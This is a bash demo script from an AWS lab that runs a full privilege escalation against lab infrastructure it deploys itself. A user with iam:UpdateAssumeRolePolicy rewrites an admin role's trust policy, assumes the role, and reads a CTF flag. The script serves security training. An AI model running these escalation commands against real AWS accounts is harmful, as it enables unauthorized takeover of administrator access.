#!/bin/bash

# Demo script for iam-updateassumerolepolicy privilege escalation
# This scenario demonstrates how a user with iam:UpdateAssumeRolePolicy permission
# can modify an admin role's trust policy to grant themselves access.


# Disable AWS CLI paging
export AWS_PAGER=""

# Colors for output
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
BLUE='\033[0;34m'
NC='\033[0m' # No Color

# Dim color for command display
DIM='\033[2m'
CYAN='\033[0;36m'

# Track attack commands for summary
ATTACK_COMMANDS=()

# Display a command before executing it
show_cmd() {
    local identity="$1"; shift
    echo -e "${DIM}[${identity}] \$ $*${NC}"
}

# Display AND record an attack command
show_attack_cmd() {
    local identity="$1"; shift
    echo -e "\n${CYAN}[${identity}] \$ $*${NC}"
    ATTACK_COMMANDS+=("$*")
}

# Configuration
STARTING_USER="pl-prod-iam-012-to-admin-starting-user"
TARGET_ROLE="pl-prod-iam-012-to-admin-target-role"

echo -e "${GREEN}========================================${NC}"
echo -e "${GREEN}IAM UpdateAssumeRolePolicy Privilege Escalation Demo${NC}"
echo -e "${GREEN}========================================${NC}\n"

# Step 1: Retrieve credentials and region from Terraform grouped outputs
echo -e "${YELLOW}Step 1: Retrieving scenario configuration from Terraform${NC}"
cd ../../../../../../..  # Navigate to root of terraform project

# Get the module output using the grouped output pattern
MODULE_OUTPUT=$(terraform output -json 2>/dev/null | jq -r '.single_account_privesc_one_hop_to_admin_iam_012_iam_updateassumerolepolicy.value // empty')

if [ -z "$MODULE_OUTPUT" ]; then
    echo -e "${RED}Error: Could not find terraform output${NC}"
    echo "Make sure you've deployed this scenario with: terraform apply"
    exit 1
fi

# Extract credentials
STARTING_ACCESS_KEY_ID=$(echo "$MODULE_OUTPUT" | jq -r '.starting_user_access_key_id')
STARTING_SECRET_ACCESS_KEY=$(echo "$MODULE_OUTPUT" | jq -r '.starting_user_secret_access_key')
TARGET_ROLE_ARN=$(echo "$MODULE_OUTPUT" | jq -r '.target_role_arn')
TARGET_ROLE_NAME=$(echo "$MODULE_OUTPUT" | jq -r '.target_role_name')

if [ "$STARTING_ACCESS_KEY_ID" == "null" ] || [ -z "$STARTING_ACCESS_KEY_ID" ]; then
    echo -e "${RED}Error: Could not extract credentials from terraform output${NC}"
    exit 1
fi

# Extract readonly credentials for observation/polling steps
READONLY_ACCESS_KEY=$(terraform output -raw prod_readonly_user_access_key_id 2>/dev/null)
READONLY_SECRET_KEY=$(terraform output -raw prod_readonly_user_secret_access_key 2>/dev/null)

if [ -z "$READONLY_ACCESS_KEY" ] || [ "$READONLY_ACCESS_KEY" == "null" ]; then
    echo -e "${RED}Error: Could not find readonly credentials in terraform output${NC}"
    exit 1
fi

# Get region
AWS_REGION=$(terraform output -raw aws_region 2>/dev/null || echo "")

if [ -z "$AWS_REGION" ]; then
    echo -e "${YELLOW}Warning: Could not retrieve region from Terraform, defaulting to us-east-1${NC}"
    AWS_REGION="us-east-1"
fi

echo "Retrieved access key for: $STARTING_USER"
echo "Access Key ID: ${STARTING_ACCESS_KEY_ID:0:10}..."
echo "ReadOnly Key ID: ${READONLY_ACCESS_KEY:0:10}..."
echo "Region: $AWS_REGION"
echo -e "${GREEN}✓ Retrieved configuration from Terraform${NC}\n"

# Navigate back to scenario directory
cd - > /dev/null

# Credential switching helpers
use_starting_creds() {
    export AWS_ACCESS_KEY_ID="$STARTING_ACCESS_KEY_ID"
    export AWS_SECRET_ACCESS_KEY="$STARTING_SECRET_ACCESS_KEY"
    unset AWS_SESSION_TOKEN
}
use_readonly_creds() {
    export AWS_ACCESS_KEY_ID="$READONLY_ACCESS_KEY"
    export AWS_SECRET_ACCESS_KEY="$READONLY_SECRET_KEY"
    unset AWS_SESSION_TOKEN
}

# Source demo permissions library for validation restriction
SCRIPT_DIR="$(cd "$(dirname "$0")" && pwd)"
source "$SCRIPT_DIR/../../../../../../../scripts/lib/demo_permissions.sh"

# Restrict helpful permissions during validation run
restrict_helpful_permissions "$SCRIPT_DIR/scenario.yaml"
setup_demo_restriction_trap "$SCRIPT_DIR/scenario.yaml"

# [EXPLOIT] Step 2: Verify starting user identity
echo -e "${YELLOW}Step 2: Verifying starting user credentials${NC}"
use_starting_creds
export AWS_REGION=$AWS_REGION
export AWS_DEFAULT_REGION="$AWS_REGION"

echo "Using region: $AWS_REGION"

show_cmd "Attacker" "aws sts get-caller-identity --query 'Arn' --output text"
CURRENT_USER=$(aws sts get-caller-identity --query 'Arn' --output text)
echo "Current identity: $CURRENT_USER"

if [[ ! $CURRENT_USER == *"$STARTING_USER"* ]]; then
    echo -e "${RED}Error: Not running as $STARTING_USER${NC}"
    exit 1
fi
echo -e "${GREEN}✓ Verified starting user identity${NC}\n"

# [OBSERVATION] Step 3: Get account ID
echo -e "${YELLOW}Step 3: Getting account ID${NC}"
use_readonly_creds
show_cmd "ReadOnly" "aws sts get-caller-identity --query 'Account' --output text"
ACCOUNT_ID=$(aws sts get-caller-identity --query 'Account' --output text)
echo "Account ID: $ACCOUNT_ID"
echo -e "${GREEN}✓ Retrieved account ID${NC}\n"

# [OBSERVATION] Step 4: Check current trust policy of target role
echo -e "${YELLOW}Step 4: Examining target admin role${NC}"
echo "Target role: $TARGET_ROLE_NAME"
echo "Target role ARN: $TARGET_ROLE_ARN"

echo -e "\nRetrieving current trust policy..."
use_readonly_creds
show_cmd "ReadOnly" "aws iam get-role --role-name $TARGET_ROLE_NAME --query 'Role.AssumeRolePolicyDocument' --output json"
CURRENT_TRUST_POLICY=$(aws iam get-role --role-name $TARGET_ROLE_NAME --query 'Role.AssumeRolePolicyDocument' --output json)
echo "Current trust policy:"
echo "$CURRENT_TRUST_POLICY" | jq '.'

# Save original trust policy for cleanup
echo "$CURRENT_TRUST_POLICY" > /tmp/original_trust_policy_iam_012.json
echo -e "${GREEN}✓ Saved original trust policy${NC}\n"

# [EXPLOIT] Step 5: Verify we cannot assume the target role yet
echo -e "${YELLOW}Step 5: Verifying we cannot assume target role yet${NC}"
use_starting_creds
echo "Attempting to assume target role (should fail)..."
show_cmd "Attacker" "aws sts assume-role --role-arn \"$TARGET_ROLE_ARN\" --role-session-name test-session"
if aws sts assume-role --role-arn "$TARGET_ROLE_ARN" --role-session-name test-session &> /dev/null; then
    echo -e "${RED}⚠ Unexpectedly able to assume target role already${NC}"
else
    echo -e "${GREEN}✓ Confirmed: Cannot assume target role (as expected)${NC}"
fi
echo ""

# [EXPLOIT] Step 6: Confirm starting principal cannot read the SSM flag
# Negative test: the starting principal has no ssm:GetParameter. This replaces
# the old iam list-users check, which no longer fails once the
# situational-awareness recon baseline (iam:ListUsers) is attached.
echo -e "${YELLOW}Step 6: Confirming starting principal cannot read SSM flag (expect AccessDenied)${NC}"
FLAG_PARAM_NAME="/pathfinding-labs/flags/iam-012-to-admin"
use_starting_creds
show_cmd "Attacker" "aws ssm get-parameter --name $FLAG_PARAM_NAME --region $AWS_REGION"
PROVE_CANT_OUTPUT=$(aws ssm get-parameter --name "$FLAG_PARAM_NAME" --region "$AWS_REGION" 2>&1 || true)
echo "$PROVE_CANT_OUTPUT"
if echo "$PROVE_CANT_OUTPUT" | grep -q "AccessDenied\|is not authorized"; then
    echo -e "${GREEN}✓ Confirmed: Cannot read the CTF flag without escalating (as expected)${NC}"
else
    echo -e "${RED}ERROR: Starting principal read the SSM flag without escalating.${NC}"
    echo -e "${RED}Remove ssm:GetParameter from the starting principal's Terraform IAM policy.${NC}"
    exit 1
fi
echo ""

# [EXPLOIT] Step 7: Update the trust policy to allow our user to assume it
echo -e "${YELLOW}Step 7: Exploiting iam:UpdateAssumeRolePolicy permission${NC}"
use_starting_creds
echo "Modifying target role trust policy to allow $STARTING_USER to assume it..."

# Get our user ARN
show_cmd "Attacker" "aws sts get-caller-identity --query 'Arn' --output text"
USER_ARN=$(aws sts get-caller-identity --query 'Arn' --output text)
echo "Our user ARN: $USER_ARN"

NEW_TRUST_POLICY=$(cat <<EOF
{
  "Version": "2012-10-17",
  "Statement": [
    {
      "Effect": "Allow",
      "Principal": {
        "AWS": "$USER_ARN"
      },
      "Action": "sts:AssumeRole"
    }
  ]
}
EOF
)

echo -e "\nNew trust policy to be applied:"
echo "$NEW_TRUST_POLICY" | jq '.'

# Update the trust policy
show_attack_cmd "Attacker" "aws iam update-assume-role-policy --role-name $TARGET_ROLE_NAME --policy-document \"$NEW_TRUST_POLICY\""
aws iam update-assume-role-policy \
    --role-name $TARGET_ROLE_NAME \
    --policy-document "$NEW_TRUST_POLICY"

echo -e "${GREEN}✓ Successfully updated trust policy!${NC}\n"

# Wait for IAM propagation (15 seconds required for IAM changes)
echo -e "${YELLOW}Waiting 15 seconds for IAM changes to propagate...${NC}"
sleep 15
echo -e "${GREEN}✓ IAM changes propagated${NC}\n"

# [OBSERVATION] Step 8: Verify the trust policy was updated
echo -e "${YELLOW}Step 8: Verifying trust policy modification${NC}"
use_readonly_creds
show_cmd "ReadOnly" "aws iam get-role --role-name $TARGET_ROLE_NAME --query 'Role.AssumeRolePolicyDocument' --output json"
UPDATED_TRUST_POLICY=$(aws iam get-role --role-name $TARGET_ROLE_NAME --query 'Role.AssumeRolePolicyDocument' --output json)
echo "Updated trust policy:"
echo "$UPDATED_TRUST_POLICY" | jq '.'
echo -e "${GREEN}✓ Trust policy successfully modified${NC}\n"

# [EXPLOIT] Step 9: Assume the target admin role
echo -e "${YELLOW}Step 9: Assuming the target admin role${NC}"
use_starting_creds
echo "Role ARN: $TARGET_ROLE_ARN"

show_attack_cmd "Attacker" "aws sts assume-role --role-arn \"$TARGET_ROLE_ARN\" --role-session-name admin-escalation-session --output json"
TARGET_CREDENTIALS=$(aws sts assume-role \
    --role-arn "$TARGET_ROLE_ARN" \
    --role-session-name admin-escalation-session \
    --output json)

# Switch to target role credentials (dynamic assumed-role creds — not replaced by helper)
export AWS_ACCESS_KEY_ID=$(echo "$TARGET_CREDENTIALS" | jq -r '.Credentials.AccessKeyId')
export AWS_SECRET_ACCESS_KEY=$(echo "$TARGET_CREDENTIALS" | jq -r '.Credentials.SecretAccessKey')
export AWS_SESSION_TOKEN=$(echo "$TARGET_CREDENTIALS" | jq -r '.Credentials.SessionToken')
# Keep region consistent
export AWS_REGION=$AWS_REGION
export AWS_DEFAULT_REGION="$AWS_REGION"

# Verify target role assumption
show_cmd "Attacker" "aws sts get-caller-identity --query 'Arn' --output text"
TARGET_IDENTITY=$(aws sts get-caller-identity --query 'Arn' --output text)
echo "New identity: $TARGET_IDENTITY"
echo -e "${GREEN}✓ Successfully assumed target admin role!${NC}\n"

# [EXPLOIT] Step 10: Escalation is proven by the CTF flag capture step
echo -e "${YELLOW}Step 10: Escalation proven by CTF flag capture${NC}"
echo ""

# [EXPLOIT] Step 11: Capture the flag
echo -e "${YELLOW}Step 11: Capture the Flag${NC}"
echo "Reading CTF flag from SSM Parameter Store using admin credentials..."

show_attack_cmd "Attacker" "aws ssm get-parameter --name /pathfinding-labs/flags/iam-012-to-admin --query 'Parameter.Value' --output text"
CTF_FLAG=$(aws ssm get-parameter \
    --name "/pathfinding-labs/flags/iam-012-to-admin" \
    --query 'Parameter.Value' \
    --output text)

echo -e "${GREEN}✓ Flag captured: ${CTF_FLAG}${NC}\n"

# Restore helpful permissions for manual exploration
restore_helpful_permissions "$SCRIPT_DIR/scenario.yaml"

# Final summary
echo -e "\n${GREEN}========================================${NC}"
echo -e "${GREEN}✅ PRIVILEGE ESCALATION SUCCESSFUL!${NC}"
echo -e "${GREEN}========================================${NC}"
echo -e "\n${YELLOW}Attack Summary:${NC}"
echo "1. Started as: $STARTING_USER"
echo "2. Used iam:UpdateAssumeRolePolicy to modify $TARGET_ROLE trust policy"
echo "3. Added our user as a trusted principal"
echo "4. Assumed the $TARGET_ROLE (which has AdministratorAccess)"
echo "5. Achieved: Full administrative access to the AWS account"
echo "6. Captured CTF flag from SSM: $CTF_FLAG"

echo -e "\n${YELLOW}Attack Path:${NC}"
echo "  $STARTING_USER → (iam:UpdateAssumeRolePolicy) → Modify Trust → (sts:AssumeRole) → $TARGET_ROLE → Administrator"

if [ ${#ATTACK_COMMANDS[@]} -gt 0 ]; then
    echo -e "\n${YELLOW}Attack Commands:${NC}"
    for cmd in "${ATTACK_COMMANDS[@]}"; do
        echo -e "  ${CYAN}\$ ${cmd}${NC}"
    done
fi

echo -e "\n${YELLOW}Attack Artifacts:${NC}"
echo "- Modified trust policy on role: $TARGET_ROLE_NAME"
echo "- Active assumed role session: admin-escalation-session"

echo -e "\n${RED}⚠ Warning: The target role's trust policy has been modified${NC}"
echo -e "${YELLOW}To clean up and restore the original trust policy:${NC}"
echo "  run plabs cleanup or use the plabs TUI/CLI"
echo ""

# Mark demo as active for plabs tracking
touch "$(dirname "$0")/.demo_active"
